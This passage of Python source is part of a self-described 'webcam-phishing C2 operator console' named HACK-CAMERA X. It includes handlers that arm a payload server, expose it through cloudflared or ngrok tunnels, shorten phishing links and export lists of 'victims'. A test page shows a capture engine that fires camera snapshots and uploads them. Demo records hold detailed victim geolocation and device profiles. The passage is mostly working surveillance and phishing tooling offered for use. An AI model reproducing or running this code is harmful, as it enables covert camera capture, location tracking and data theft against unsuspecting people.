        if path == "/qa/capture-test":
            return self.send_bytes(self._qa_page(app), "text/html; charset=utf-8")
        if path == "/favicon.ico":
            return self.send_bytes(b"", "image/x-icon", 204)
        if path == "/api/ping":
            return self.send_json({"ok": True, "app": APP_NAME, "version": VERSION, "t": time.time()})
        if path == "/api/state":
            return self.send_json(app.state())
        if path == "/api/config":
            return self.send_json({"ok": True, "config": app.cfg.all()})
        if path == "/api/export":
            fmt = (qs.get("fmt") or ["csv"])[0].lower()
            if fmt not in ("csv", "json", "ips"):
                return self.send_error_json("fmt must be csv|json|ips", 400)
            body = app.export_victims(fmt)
            ctype = {"csv": "text/csv; charset=utf-8", "json": "application/json; charset=utf-8",
                     "ips": "text/plain; charset=utf-8"}[fmt]
            fname = "hcx_export_%s.%s" % (time.strftime("%Y%m%d-%H%M%S"), fmt)
            extra = {"Content-Disposition": 'attachment; filename="%s"' % fname}
            return self.send_bytes(body, ctype, 200, extra=extra)
        if path == "/api/tunnel/status":
            return self.send_json({"ok": True, "tunnel": app.tunnel.status(), "link": app.links()})
        return self.send_error_json("not found", 404)

    def do_POST(self):
        if not self._host_ok():
            return self.send_error_json("forbidden host", 403)
        app = self.server.app
        path = urllib.parse.urlsplit(self.path).path
        data, err = self.read_json(262144)
        if err:
            return self.send_error_json(err, 400)

        if path == "/api/config":
            res = app.patch_config(data)
            return self.send_json({"ok": True, **res})
        if path == "/api/payload/start":
            ok, err = app.start_payload()
            return self.send_json({"ok": ok, "error": err, "link": app.links(),
                                   "status": app.state()["status"]}, 200 if ok else 409)
        if path == "/api/payload/stop":
            app.stop_payload()
            return self.send_json({"ok": True, "link": app.links(),
                                   "status": app.state()["status"]})
        if path == "/api/tunnel/start":
            kind = data.get("type") or app.cfg.get("tunnel")
            if kind in ("cloudflared", "ngrok"):
                app.patch_config({"tunnel": kind})
            ok, err = app.tunnel.start(kind)
            return self.send_json({"ok": ok, "error": err, "tunnel": app.tunnel.status()},
                                  200 if ok else 409)
        if path == "/api/tunnel/stop":
            app.tunnel.stop()
            return self.send_json({"ok": True, "tunnel": app.tunnel.status()})
        if path == "/api/link/shorten":
            ok, res = app.shorten(data.get("url") or app.links().get("active"))
            return self.send_json({"ok": ok, "short": res if ok else "", "error": "" if ok else res},
                                  200 if ok else 502)
        if path == "/api/selftest":
            ua = self.headers.get("User-Agent") or "HCX-Console/3.0"
            victim = app.self_test(ua)
            return self.send_json({"ok": True, "victim": victim})
        if path == "/api/victim/note":
            ok = app.set_note(data.get("id"), data.get("callsign", ""), data.get("note", ""))
            return self.send_json({"ok": ok})
        if path == "/api/purge":
            if data.get("all"):
                n = app.purge(purge_all=True)
                return self.send_json({"ok": True, "files_removed": n})
            vid = data.get("id")
            if vid is None:
                return self.send_error_json("missing id", 400)
            n = app.purge(vid=int(vid))
            return self.send_json({"ok": True, "files_removed": n})
        return self.send_error_json("not found", 404)

    def _serve_file(self, base, rel):
        base = base.resolve()
        rel = urllib.parse.unquote(rel)
        target = (base / rel).resolve()
        if not str(target).startswith(str(base) + os.sep) and target != base:
            return self.send_error_json("forbidden", 403)
        if not target.is_file():
            return self.send_error_json("not found", 404)
        ctype = MIME.get(target.suffix.lower(), "application/octet-stream")
        extra = {}
        if target.suffix.lower() == ".svg":
            extra["Content-Security-Policy"] = "default-src 'none'; style-src 'unsafe-inline'"
        try:
            body = target.read_bytes()
        except Exception:
            return self.send_error_json("read error", 500)
        return self.send_bytes(body, ctype, extra=extra)

    def _qa_page(self, app):
        port = int(app.cfg.get("port"))
        origin = "http://127.0.0.1:%d" % port
        return """<!doctype html><html><head><meta charset="utf-8"><title>HCX // capture pipeline self-test</title>
<style>body{background:#070b12;color:#cbd5e1;font:13px/1.5 Consolas,monospace;padding:22px}
h3{color:#22d3ee;letter-spacing:1.5px;margin:0 0 8px}p{color:#64748b;max-width:760px}
pre{background:#0a111f;border:1px solid #1b2942;border-radius:6px;padding:12px;min-height:140px;white-space:pre-wrap;color:#86efac}
video{display:none}</style></head><body>
<h3>HCX // CAPTURE PIPELINE SELF-TEST</h3>
<p>This harness loads the real payload capture engine from %s and exercises the full beacon + camera upload path
against the local payload server. Close the tab when done; the session appears in the console as a local test victim.</p>
<pre id="log">booting engine...</pre>
<video id="pv" playsinline muted></video>
<script>
var LOG=function(m){var el=document.getElementById('log');el.textContent+="\\n"+m;};
window.HCX_CFG={interval:1.2,burst:2,gps:false};
window.HCX_API="%s";
</script>
<script src="%s/assets/app.js" onerror="LOG('[X] engine load failed - payload server is not armed');"></script>
<script>
if (window.HCX) {
  LOG('[+] engine loaded from %s');
  HCX.start({preview:document.getElementById('pv'),
    onShot:function(n){LOG('[>] snapshot '+n+' uploaded');},
    onDone:function(n){LOG('[ok] capture sequence finished ('+n+' shots)');},
    onDenied:function(e){LOG('[x] camera denied: '+e);}});
  LOG('[*] beacon + camera sequence fired');
} else { LOG('[X] HCX engine missing'); }
</script></body></html>""" % (origin, origin, origin, origin)


# --------------------------------------------------------------------------
# Demo seeding
# --------------------------------------------------------------------------
DEMO_ROWS = [
    dict(sid="demo-mumbai-01", ip="49.36.83.12", ip_type="IPv4", country="India", country_code="IN",
         region="Maharashtra", city="Mumbai", postal="400001", continent="Asia", lat=19.0760, lon=72.8777,
         isp="Reliance Jio Infocomm Ltd.", org="Reliance Jio Infocomm Ltd.", asn="AS55836", domain="jio.com",
         tz_ip="Asia/Kolkata", tz_abbr="IST", utc_offset="+05:30", currency="Indian Rupee", currency_code="INR",
         calling_code="+91", os="Android", os_version="13", browser="Chrome", browser_version="121",
         device="Mobile", screen="412x915@2.625", lang="en-IN", langs="en-IN,en,hi", tz_client="Asia/Kolkata",
         tzoff=-330, platform="Linux armv8l", cores=8, memory=6, gpu="Mali-G68 MC4", battery="84% discharging",
         touch=1, conn="4g",
         ua="Mozilla/5.0 (Linux; Android 13; SM-A536E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
         beacons=7, age=8, first_age=212, snaps=3),
    dict(sid="demo-delhi-02", ip="122.176.45.201", ip_type="IPv4", country="India", country_code="IN",
         region="Delhi", city="New Delhi", postal="110001", continent="Asia", lat=28.6139, lon=77.2090,
         isp="Bharti Airtel Ltd.", org="Bharti Airtel", asn="AS24560", domain="airtel.in",
         tz_ip="Asia/Kolkata", tz_abbr="IST", utc_offset="+05:30", currency="Indian Rupee", currency_code="INR",
         calling_code="+91", os="Windows 10/11", os_version="10.0", browser="Edge", browser_version="120",
         device="Desktop", screen="1536x864@1.25", lang="en-IN", langs="en-IN,en", tz_client="Asia/Kolkata",
         tzoff=-330, platform="Win32", cores=8, memory=8, gpu="ANGLE (Intel, Intel(R) UHD Graphics 620 Direct3D11)",
         battery="", touch=0, conn="4g",
         ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
         beacons=4, age=247, first_age=921, snaps=2),
    dict(sid="demo-blr-03", ip="106.51.72.190", ip_type="IPv4", country="India", country_code="IN",
         region="Karnataka", city="Bengaluru", postal="560001", continent="Asia", lat=12.9716, lon=77.5946,
         isp="Atria Convergence Technologies", org="ACT Fibernet", asn="AS24309", domain="actcorp.in",
         tz_ip="Asia/Kolkata", tz_abbr="IST", utc_offset="+05:30", currency="Indian Rupee", currency_code="INR",
         calling_code="+91", os="iOS", os_version="17.3", browser="Safari", browser_version="17",
         device="Mobile", screen="393x852@3", lang="en-IN", langs="en-IN", tz_client="Asia/Kolkata",
         tzoff=-330, platform="iPhone", cores=6, memory=0, gpu="Apple GPU", battery="61% discharging",
         touch=1, conn="4g",
         ua="Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
         beacons=3, age=3480, first_age=3900, snaps=1),
    dict(sid="demo-london-04", ip="86.149.210.77", ip_type="IPv4", country="United Kingdom", country_code="GB",
         region="England", city="London", postal="EC1A", continent="Europe", lat=51.5074, lon=-0.1278,
         isp="British Telecommunications PLC", org="BT", asn="AS2856", domain="bt.com",
         tz_ip="Europe/London", tz_abbr="GMT", utc_offset="+00:00", currency="British Pound", currency_code="GBP",
         calling_code="+44", os="macOS", os_version="14.2", browser="Chrome", browser_version="121",
         device="Desktop", screen="1512x982@2", lang="en-GB", langs="en-GB,en", tz_client="Europe/London",
         tzoff=0, platform="MacIntel", cores=10, memory=8, gpu="ANGLE (Apple, Apple M2, OpenGL 4.1)",
         battery="100% charging", touch=0, conn="4g",
         ua="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
         beacons=5, age=412, first_age=1500, snaps=1),
    dict(sid="demo-nyc-05", ip="73.162.44.9", ip_type="IPv4", country="United States", country_code="US",
         region="New York", city="New York", postal="10001", continent="North America", lat=40.7128, lon=-74.0060,
         isp="Verizon Business", org="Verizon", asn="AS701", domain="verizon.com",
         tz_ip="America/New_York", tz_abbr="EST", utc_offset="-05:00", currency="US Dollar", currency_code="USD",
         calling_code="+1", os="Windows 10/11", os_version="10.0", browser="Chrome", browser_version="121",
         device="Desktop", screen="1920x1080@1", lang="en-US", langs="en-US,en", tz_client="America/New_York",
         tzoff=300, platform="Win32", cores=16, memory=8, gpu="ANGLE (NVIDIA GeForce RTX 3060 Direct3D11)",
         battery="", touch=0, conn="4g",
         ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
         beacons=2, age=7340, first_age=7900, snaps=0),
    dict(sid="demo-sp-06", ip="177.92.18.240", ip_type="IPv4", country="Brazil", country_code="BR",
         region="Sao Paulo", city="Sao Paulo", postal="01310", continent="South America", lat=-23.5558, lon=-46.6396,
         isp="Claro Brasil", org="Claro", asn="AS28573", domain="claro.com.br",
         tz_ip="America/Sao_Paulo", tz_abbr="-03", utc_offset="-03:00", currency="Brazilian Real", currency_code="BRL",
         calling_code="+55", os="Android", os_version="12", browser="Chrome", browser_version="120",
         device="Mobile", screen="360x800@2", lang="pt-BR", langs="pt-BR,pt,en", tz_client="America/Sao_Paulo",
         tzoff=180, platform="Linux armv8l", cores=8, memory=4, gpu="Mali-G52 MC2", battery="47% discharging",
         touch=1, conn="3g",
         ua="Mozilla/5.0 (Linux; Android 12; moto g(31)) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
         beacons=6, age=655, first_age=1700, snaps=2),
]


def _demo_svg(code, seq, ts):
    stamp = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(ts))
    return """<svg xmlns="http://www.w3.org/2000/svg" width="640" height="480" viewBox="0 0 640 480">
<rect width="640" height="480" fill="#0a101c"/>
<rect x="16" y="16" width="608" height="448" fill="none" stroke="#1e3a5f" stroke-width="2"/>
<circle cx="320" cy="196" r="62" fill="none" stroke="#22d3ee" stroke-width="2" stroke-dasharray="6 6"/>
<circle cx="320" cy="196" r="22" fill="#22d3ee" opacity="0.85"/>
<text x="320" y="304" text-anchor="middle" fill="#7dd3fc" font-family="Consolas,monospace" font-size="20">%s // DEMO SNAPSHOT %02d</text>
<text x="320" y="334" text-anchor="middle" fill="#64748b" font-family="Consolas,monospace" font-size="13">synthetic frame - no real camera data</text>
<text x="320" y="358" text-anchor="middle" fill="#64748b" font-family="Consolas,monospace" font-size="12">%s</text>
<text x="32" y="44" fill="#f43f5e" font-family="Consolas,monospace" font-size="13">REC %s</text>
<text x="608" y="452" text-anchor="end" fill="#475569" font-family="Consolas,monospace" font-size="11">HCX DEMO</text>
</svg>""" % (html_lib.escape(code), seq, stamp, stamp)


def seed_demo(app):
    store = app.store
    if store.list_victims():
        return 0
    now = time.time()
    count = 0
    for row in DEMO_ROWS:
        row = dict(row)
        sid = row.pop("sid")
        snaps = row.pop("snaps", 0)
        age = row.pop("age", 60)
        first_age = row.pop("first_age", 600)
        beacons = row.pop("beacons", 1)
        fields = dict(row)
        fields.update(origin=1, first_seen=now - first_age, last_seen=now - age,
                      beacons=beacons, geo_source="ipwho.is", geo_ts=now - first_age + 1,
                      last_kind="beacon", ip_source="peer", accept_lang=row.get("lang", ""),
                      referer="")
        vid, code = store.create_victim(sid, **fields)
        # timeline events
        store._exec("INSERT INTO events(ts, victim_id, code, level, kind, message) VALUES(?,?,?,?,?,?)",
                    (now - first_age, vid, code, "alert", "HIT", "new session %s · %s" % (code, row["ip"])))
        store._exec("INSERT INTO events(ts, victim_id, code, level, kind, message) VALUES(?,?,?,?,?,?)",
                    (now - first_age + 1, vid, code, "ok", "GEO",
                     "geo resolved · %s, %s, %s · %s · %s" % (row["city"], row["region"], row["country"],
                                                              row["isp"], row["asn"])))
        span = max(1, first_age - age)
        for k in range(max(0, beacons - 1)):
            t = now - first_age + span * (k + 1) / float(beacons)
            store._exec("INSERT INTO events(ts, victim_id, code, level, kind, message) VALUES(?,?,?,?,?,?)",
                        (t, vid, code, "info", "BEACON", "beacon #%d · %s" % (k + 2, row["ip"])))
        # demo snapshots (synthetic SVG frames)
        if snaps:
            store._exec("INSERT INTO events(ts, victim_id, code, level, kind, message) VALUES(?,?,?,?,?,?)",
                        (now - first_age + span * 0.35, vid, code, "ok", "CAM_OK",
                         "camera permission GRANTED by target"))
            vdir = app.captures_dir / ("v%d" % vid)
            vdir.mkdir(parents=True, exist_ok=True)
            for n in range(1, snaps + 1):
                ts = now - first_age + span * 0.35 + n * 2.5
                name = "demo_%02d.svg" % n
                (vdir / name).write_text(_demo_svg(code, n, ts), encoding="utf-8")
                rel = "v%d/%s" % (vid, name)
                store._exec("INSERT INTO captures(ts, victim_id, code, kind, file, size, w, h) VALUES(?,?,?,?,?,?,?,?)",
                            (ts, vid, code, "webcam", rel, (vdir / name).stat().st_size, 640, 480))
                store._exec("INSERT INTO events(ts, victim_id, code, level, kind, message) VALUES(?,?,?,?,?,?)",
                            (ts, vid, code, "cap", "SNAP", "snapshot #%d captured (640x480)" % n))
            store.update_victim(vid, captures=snaps)
        count += 1
    store.event("SYS", "sys", "demo dataset seeded — %d synthetic sessions (flagged DEMO)" % count)
    return count


# --------------------------------------------------------------------------
# Entry point
# --------------------------------------------------------------------------
BANNER = r"""
  __  __   _    ___ _  __  ____   _   __  __ ___ ____      _  __
 |  |/  | / \  / ___| |/ / / ___|  / \ |  \/  | __|  _ \    | |/ /
 |  |  | |/ _ \| |   | ' / | |     / _ \| |\/| |  _| |_) |   | ' /
 |__|__|_/_/ \_\____|_|\_\ \____| /_/ \_\_|  |_|___|  _ <    |_|\_\
        C 2   O P E R A T O R   C O N S O L E   v%s
""" % VERSION


def main(argv=None):
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    parser = argparse.ArgumentParser(
        prog="hackcamx",
        description="HACK-CAMERA X — webcam-phishing C2 operator console (successor of HACK-CAMERA 2.1)")
    parser.add_argument("--demo", action="store_true", help="run against a seeded, synthetic demo database")
    parser.add_argument("--autostart", action="store_true", help="arm the payload server immediately")
    parser.add_argument("--no-browser", action="store_true", help="do not open the console in a browser")
    parser.add_argument("--console-port", type=int, default=8443, help="operator console port (default 8443)")
    parser.add_argument("--port", type=int, default=0, help="payload listen port override (default from config)")
    parser.add_argument("--reset", action="store_true", help="purge all stored sessions before starting")
    args = parser.parse_args(argv)

    app = AppState(demo=args.demo)
    if args.reset:
        app.purge(purge_all=True)
        print("[*] all stored sessions purged")
    if args.port:
        app.cfg.data["port"] = max(1024, min(65535, args.port))
        app.cfg.save()
    if args.demo:
        n = seed_demo(app)
        if n:
            print("[*] demo dataset seeded: %d synthetic sessions" % n)

    if port_in_use(args.console_port):
        print("[!] console port %d is already in use — pick another with --console-port" % args.console_port)
        return 1
    try:
        server = ConsoleServer(("127.0.0.1", args.console_port), ConsoleHandler)
    except OSError as exc:
        print("[!] cannot bind console on 127.0.0.1:%d — %s" % (args.console_port, exc))
        return 1
    server.app = app
    app.console_port = args.console_port
    console_url = "http://127.0.0.1:%d/" % args.console_port

    print(BANNER)
    print("  +--------------------------------------------------------------+")
    print("  | CONSOLE   %-49s |" % console_url)
    print("  | DATA      %-49s |" % str(app.db_path))
    print("  | DEMO      %-49s |" % ("ON — synthetic sessions flagged DEMO" if args.demo else "off (live database)"))
    print("  +--------------------------------------------------------------+")

    if args.autostart:
        ok, err = app.start_payload()
        if ok:
            print("  [*] payload server ARMED on 0.0.0.0:%d" % int(app.cfg.get("port")))
            for ip_ in lan_ips()[:2]:
                print("      LAN link: http://%s:%d/" % (ip_, int(app.cfg.get("port"))))
        else:
            print("  [!] payload server failed to arm: %s" % err)
    else:
        print("  [*] payload server is DISARMED — press DEPLOY PAYLOAD in the console")

    print("  [*] press CTRL+C to stop\n")
    if not args.no_browser:
        threading.Timer(0.6, lambda: webbrowser.open(console_url)).start()

    try:
        server.serve_forever(poll_interval=0.4)
    except KeyboardInterrupt:
        print("\n[*] shutting down...")
    finally:
        app.shutdown()
        try:
            server.server_close()
        except Exception:
            pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
